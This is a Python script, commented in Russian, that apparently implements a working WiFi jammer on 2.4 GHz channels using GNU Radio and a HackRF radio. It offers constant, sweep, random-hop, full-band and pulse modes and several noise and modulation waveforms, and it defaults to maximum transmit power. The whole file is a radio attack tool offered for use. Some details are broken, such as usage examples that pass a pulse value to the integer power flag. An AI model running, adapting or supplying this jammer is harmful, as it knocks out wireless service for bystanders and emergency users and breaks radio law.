#!/usr/bin/env python3
"""
WiFi Jammer — оптимизированный SDR-джеммер для 2.4 ГГц WiFi.
Основан на floodair_final.py, но заточен под WiFi-каналы.

Режимы:
  1 — Constant: глушит один канал
  2 — Sweep: проход по всем каналам
  3 — Random hop: случайные каналы
  4 — Full band: шум на весь диапазон 2400-2500 МГц
  5 — Pulse: импульсный режим (экономит энергию)

Типы сигнала (waveform):
  1 — Sine (неэффективно для WiFi)
  2 — QPSK (OFDM-подобный, хорошо глушит WiFi)
  3 — Noise (белый шум, самый эффективный)
  4 — BPSK
  5 — 8PSK
  6 — OOK
  7 — FSK

Использование:
  sudo python3 wifi_jammer.py -c 6                    # Глушить 6-й канал
  sudo python3 wifi_jammer.py -c 1-13 -m 2 -w 3       # Sweep по всем каналам
  sudo python3 wifi_jammer.py -c 1,6,11 -m 3 -w 3     # Random hop по 1,6,11
  sudo python3 wifi_jammer.py -c all -m 4 -w 3         # Full band шум
  sudo python3 wifi_jammer.py -c 6 -m 5 -w 3 -p 0.1   # Pulse режим
"""

import argparse
import time
import random
import sys
import numpy as np
from gnuradio import gr, blocks, analog, digital
import osmosdr

# WiFi-каналы 2.4 ГГц (центр частоты в МГц)
WIFI_CHANNELS = {
    1: 2412, 2: 2417, 3: 2422, 4: 2427,
    5: 2432, 6: 2437, 7: 2442, 8: 2447,
    9: 2452, 10: 2457, 11: 2462, 12: 2467, 13: 2472,
}

# Диапазон 2.4 ГГц ISM
WIFI_BAND_START = 2400  # MHz
WIFI_BAND_END = 2500    # MHz


class WiFiJammer:
    def __init__(self, options):
        self.options = options
        self.tb = None
        self.sink = None
        self.source = None
        self.setup_once = False

        # Параметры
        self.sample_rate = 20e6  # 20 MSPS — достаточно для WiFi-канала (20 МГц)
        self.bandwidth = 20e6    # 20 МГц — ширина WiFi-канала
        self.signal_power = options.get("power", 47)
        self.signal_type = options.get("waveform", 3)  # По умолчанию noise
        self.hopper_delay = options.get("delay", 0.01)
        self.pulse_width = options.get("pulse_width", 0.1)
        self.pulse_gap = options.get("pulse_gap", 0.05)
        self.verbose = options.get("verbose", False)

        # SoapySDR строка
        self.soapy_string = options.get(
            "device",
            "hackrf=0,bias_tx=0,if_gain=47,multiply_const=6"
        )

        # Парсим каналы
        self.channels = self._parse_channels(options.get("channels", "6"))

    def _parse_channels(self, chan_str):
        """Парсит строку каналов: '6', '1-13', '1,6,11', 'all'"""
        if chan_str.lower() == "all":
            return list(WIFI_CHANNELS.keys())

        channels = []
        parts = chan_str.split(",")
        for part in parts:
            part = part.strip()
            if "-" in part:
                start, end = part.split("-")
                channels.extend(range(int(start), int(end) + 1))
            else:
                channels.append(int(part))

        # Фильтруем только существующие каналы
        channels = [ch for ch in channels if ch in WIFI_CHANNELS]
        if not channels:
            print(f"[!] Нет валидных каналов. Используй 1-13")
            sys.exit(1)

        return sorted(set(channels))

    def _setup_sink(self, freq_mhz):
        """Настройка SDR-приёмника на частоту"""
        freq_hz = freq_mhz * 1e6

        if not self.sink:
            print(f"[*] Инициализация SDR: {self.soapy_string}")
            try:
                self.sink = osmosdr.sink(args=self.soapy_string)
            except Exception as e:
                print(f"[!] Ошибка инициализации SDR: {e}")
                sys.exit(1)

        self.sink.set_sample_rate(self.sample_rate)
        self.sink.set_center_freq(freq_hz, 0)
        self.sink.set_freq_corr(0, 0)
        self.sink.set_gain(0, 0)  # RF gain
        self.sink.set_if_gain(self.signal_power, 0)
        self.sink.set_bb_gain(20, 0)
        self.sink.set_bandwidth(self.bandwidth, 0)

        if self.verbose:
            print(f"    Частота: {freq_mhz} МГц")
            print(f"    Sample rate: {self.sample_rate/1e6} МГц")
            print(f"    Bandwidth: {self.bandwidth/1e6} МГц")
            print(f"    Power: {self.signal_power} dB")

    def _build_waveform(self):
        """Создаёт waveform для глушения"""
        if self.source:
            return

        throttle = blocks.throttle(gr.sizeof_gr_complex * 1, self.sample_rate, True)

        # Выбор типа сигнала
        if self.signal_type == 1:
            # Sine — простой тон
            if self.verbose:
                print("[*] Сигнал: Sine")
            self.source = analog.sig_source_c(
                self.sample_rate, analog.GR_SIN_WAVE, 1000, 1, 0, 0
            )

        elif self.signal_type == 2:
            # QPSK — OFDM-подобный, хорошо глушит WiFi
            if self.verbose:
                print("[*] Сигнал: QPSK (OFDM-подобный)")
            constellation = digital.constellation_rect(
                [-1 - 1j, -1 + 1j, 1 + 1j, 1 - 1j],
                [0, 1, 3, 2], 4, 2, 2, 1, 1
            ).base()
            mod = digital.generic_mod(
                constellation=constellation,
                differential=True,
                samples_per_symbol=4,
                pre_diff_code=True,
                excess_bw=0.035,
                verbose=False,
            )
            data = np.random.randint(0, 255, 1000).tolist()
            self.source = blocks.vector_source_b(data, True)
            self.tb.connect(self.source, mod)
            self.tb.connect(mod, throttle, self.sink)
            return

        elif self.signal_type == 3:
            # Noise — белый шум (самый эффективный для глушения)
            if self.verbose:
                print("[*] Сигнал: White Noise (рекомендуется)")
            self.source = analog.noise_source_c(
                analog.GR_UNIFORM, 1.0, random.randint(11111, 55555)
            )

        elif self.signal_type == 4:
            # BPSK
            if self.verbose:
                print("[*] Сигнал: BPSK")
            constellation = digital.constellation_rect(
                [-1 + 0j, 1 + 0j], [0, 1], 2, 1, 1, 1, 1
            ).base()
            mod = digital.generic_mod(
                constellation=constellation,
                differential=False,
                samples_per_symbol=2,
                pre_diff_code=False,
                excess_bw=0.35,
                verbose=False,
            )
            data = np.random.randint(0, 2, 1000).tolist()
            self.source = blocks.vector_source_b(data, True)
            self.tb.connect(self.source, mod)
            self.tb.connect(mod, throttle, self.sink)
            return

        elif self.signal_type == 5:
            # 8PSK
            if self.verbose:
                print("[*] Сигнал: 8PSK")
            constellation = digital.constellation_rect([
                np.exp(1j * np.pi * k / 4) for k in range(8)
            ], list(range(8)), 8, 3, 3, 1, 1).base()
            mod = digital.generic_mod(
                constellation=constellation,
                differential=False,
                samples_per_symbol=4,
                pre_diff_code=False,
                excess_bw=0.35,
                verbose=False,
            )
            data = np.random.randint(0, 8, 1000).tolist()
            self.source = blocks.vector_source_b(data, True)
            self.tb.connect(self.source, mod)
            self.tb.connect(mod, throttle, self.sink)
            return

        elif self.signal_type == 6:
            # OOK
            if self.verbose:
                print("[*] Сигнал: OOK")
            data = np.random.randint(0, 2, 1000).tolist()
            self.source = blocks.vector_source_b(data, True)
            self.tb.connect(self.source, throttle, self.sink)
            return

        elif self.signal_type == 7:
            # FSK
            if self.verbose:
                print("[*] Сигнал: FSK")
            try:
                fsk_mod = digital.fsk_mod(
                    samples_per_symbol=4,
                    bits_per_symbol=1,
                    freq_deviation=1000,
                    sample_rate=self.sample_rate,
                    output_rate=self.sample_rate,
                    verbose=False,
                )
            except AttributeError:
                # Fallback: простой FSK через два тона
                data = np.random.randint(0, 2, 1000).tolist()
                src = blocks.vector_source_b(data, True)
                # Конвертируем байты в комплекс
                float_to_complex = blocks.float_to_complex(1)
                self.tb.connect(src, float_to_complex, throttle, self.sink)
                return

            data = np.random.randint(0, 2, 1000).tolist()
            self.source = blocks.vector_source_b(data, True)
            self.tb.connect(self.source, fsk_mod)
            self.tb.connect(fsk_mod, throttle, self.sink)
            return

        else:
            print(f"[!] Неизвестный тип сигнала: {self.signal_type}")
            sys.exit(1)

        # Для простых сигналов (sine, noise) — прямое соединение
        self.tb.connect(self.source, throttle, self.sink)

    def _jam_channel(self, freq_mhz):
        """Глушить один канал"""
        if self.verbose:
            print(f"\n[*] Глушение канала...", end="", flush=True)

        if not self.setup_once:
            self.tb = gr.top_block()
            self._setup_sink(freq_mhz)
            self._build_waveform()
            self.setup_once = True
        else:
            self._setup_sink(freq_mhz)

        self.tb.start()
        if self.verbose:
            print(f" {freq_mhz} МГц")

    def _stop(self):
        """Остановить передачу"""
        try:
            self.tb.stop()
            self.tb.wait()
        except:
            pass

    def run(self):
        """Запуск джеммера в выбранном режиме"""
        mode = self.options.get("mode", 1)

        print(f"[*] WiFi Jammer v1.0")
        print(f"[*] Режим: {mode}")
        print(f"[*] Каналы: {', '.join(map(str, self.channels))}")
        print(f"[*] Сигнал: {self.signal_type}")
        print(f"[*] Мощность: {self.signal_power} dB")
        print(f"[*] SDR: {self.soapy_string}")
        print()

        if mode == 1:
            self._mode_constant()
        elif mode == 2:
            self._mode_sweep()
        elif mode == 3:
            self._mode_random_hop()
        elif mode == 4:
            self._mode_full_band()
        elif mode == 5:
            self._mode_pulse()
        else:
            print(f"[!] Неизвестный режим: {mode}")
            sys.exit(1)

    def _mode_constant(self):
        """Режим 1: Constant — глушить один канал"""
        ch = self.channels[0]
        freq = WIFI_CHANNELS[ch]
        print(f"[*] Режим: Constant — канал {ch} ({freq} МГц)")
        print("[*] Нажми Ctrl+C для остановки\n")

        try:
            self._jam_channel(freq)
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[*] Остановка...")
        finally:
            self._stop()

    def _mode_sweep(self):
        """Режим 2: Sweep — проход по всем каналам"""
        print(f"[*] Режим: Sweep — проход по {len(self.channels)} каналам")
        print(f"[*] Задержка на канал: {self.hopper_delay} сек")
        print("[*] Нажми Ctrl+C для остановки\n")

        try:
            while True:
                for ch in self.channels:
                    freq = WIFI_CHANNELS[ch]
                    self._jam_channel(freq)
                    time.sleep(self.hopper_delay)
                    self._stop()
                    self.setup_once = False  # Пересоздаём flowgraph для каждого канала
        except KeyboardInterrupt:
            print("\n[*] Остановка...")
        finally:
            self._stop()

    def _mode_random_hop(self):
        """Режим 3: Random hop — случайные каналы"""
        print(f"[*] Режим: Random Hop — {len(self.channels)} каналов")
        print(f"[*] Задержка на канал: {self.hopper_delay} сек")
        print("[*] Нажми Ctrl+C для остановки\n")

        try:
            while True:
                ch = random.choice(self.channels)
                freq = WIFI_CHANNELS[ch]
                self._jam_channel(freq)
                time.sleep(self.hopper_delay)
                self._stop()
                self.setup_once = False
        except KeyboardInterrupt:
            print("\n[*] Остановка...")
        finally:
            self._stop()

    def _mode_full_band(self):
        """Режим 4: Full band — шум на весь диапазон 2.4 ГГц"""
        # Для full band нужно установить bandwidth = 100 МГц
        self.bandwidth = 100e6
        self.sample_rate = 100e6  # Максимум для HackRF

        center_freq = (WIFI_BAND_START + WIFI_BAND_END) // 2  # 2450 МГц
        print(f"[*] Режим: Full Band — {WIFI_BAND_START}-{WIFI_BAND_END} МГц")
        print(f"[*] Центр: {center_freq} МГц")
        print(f"[*] Bandwidth: {self.bandwidth/1e6} МГц")
        print(f"[*] Sample rate: {self.sample_rate/1e6} МГц")
        print("[*] Нажми Ctrl+C для остановки\n")

        try:
            self._jam_channel(center_freq)
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[*] Остановка...")
        finally:
            self._stop()

    def _mode_pulse(self):
        """Режим 5: Pulse — импульсный режим (экономит энергию)"""
        print(f"[*] Режим: Pulse")
        print(f"[*] Ширина импульса: {self.pulse_width} сек")
        print(f"[*] Пауза: {self.pulse_gap} сек")
        print("[*] Нажми Ctrl+C для остановки\n")

        try:
            while True:
                for ch in self.channels:
                    freq = WIFI_CHANNELS[ch]
                    self._jam_channel(freq)
                    time.sleep(self.pulse_width)
                    self._stop()
                    self.setup_once = False
                    time.sleep(self.pulse_gap)
        except KeyboardInterrupt:
            print("\n[*] Остановка...")
        finally:
            self._stop()


def main():
    parser = argparse.ArgumentParser(
        description="WiFi Jammer — SDR-джеммер для 2.4 ГГц WiFi",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Примеры:
  sudo python3 wifi_jammer.py -c 6                    # Глушить 6-й канал
  sudo python3 wifi_jammer.py -c 1-13 -m 2 -w 3       # Sweep по всем каналам
  sudo python3 wifi_jammer.py -c 1,6,11 -m 3 -w 3     # Random hop
  sudo python3 wifi_jammer.py -c all -m 4 -w 3         # Full band шум
  sudo python3 wifi_jammer.py -c 6 -m 5 -w 3 -p 0.1   # Pulse режим
        """
    )

    parser.add_argument(
        "-c", "--channels",
        help="Каналы WiFi: '6', '1-13', '1,6,11', 'all'",
        default="6"
    )
    parser.add_argument(
        "-m", "--mode",
        help="Режим: 1=Constant, 2=Sweep, 3=Random hop, 4=Full band, 5=Pulse",
        type=int,
        default=1,
        choices=[1, 2, 3, 4, 5]
    )
    parser.add_argument(
        "-w", "--waveform",
        help="Тип сигнала: 1=Sine, 2=QPSK, 3=Noise, 4=BPSK, 5=8PSK, 6=OOK, 7=FSK",
        type=int,
        default=3,
        choices=[1, 2, 3, 4, 5, 6, 7]
    )
    parser.add_argument(
        "-p", "--power",
        help="Мощность сигнала в dB (0-47 для HackRF)",
        type=int,
        default=47
    )
    parser.add_argument(
        "-d", "--delay",
        help="Задержка на канал в секундах (для sweep/hop)",
        type=float,
        default=0.01
    )
    parser.add_argument(
        "--pulse-width",
        help="Ширина импульса в секундах (для pulse режима)",
        type=float,
        default=0.1
    )
    parser.add_argument(
        "--pulse-gap",
        help="Пауза между импульсами в секундах (для pulse режима)",
        type=float,
        default=0.05
    )
    parser.add_argument(
        "--device",
        help="SoapySDR строка устройства",
        default="hackrf=0,bias_tx=0,if_gain=47,multiply_const=6"
    )
    parser.add_argument(
        "-v", "--verbose",
        help="Подробный вывод",
        action="store_true"
    )

    args = parser.parse_args()

    options = {
        "channels": args.channels,
        "mode": args.mode,
        "waveform": args.waveform,
        "power": args.power,
        "delay": args.delay,
        "pulse_width": args.pulse_width,
        "pulse_gap": args.pulse_gap,
        "device": args.device,
        "verbose": args.verbose,
    }

    jammer = WiFiJammer(options)
    jammer.run()


if __name__ == "__main__":
    main()
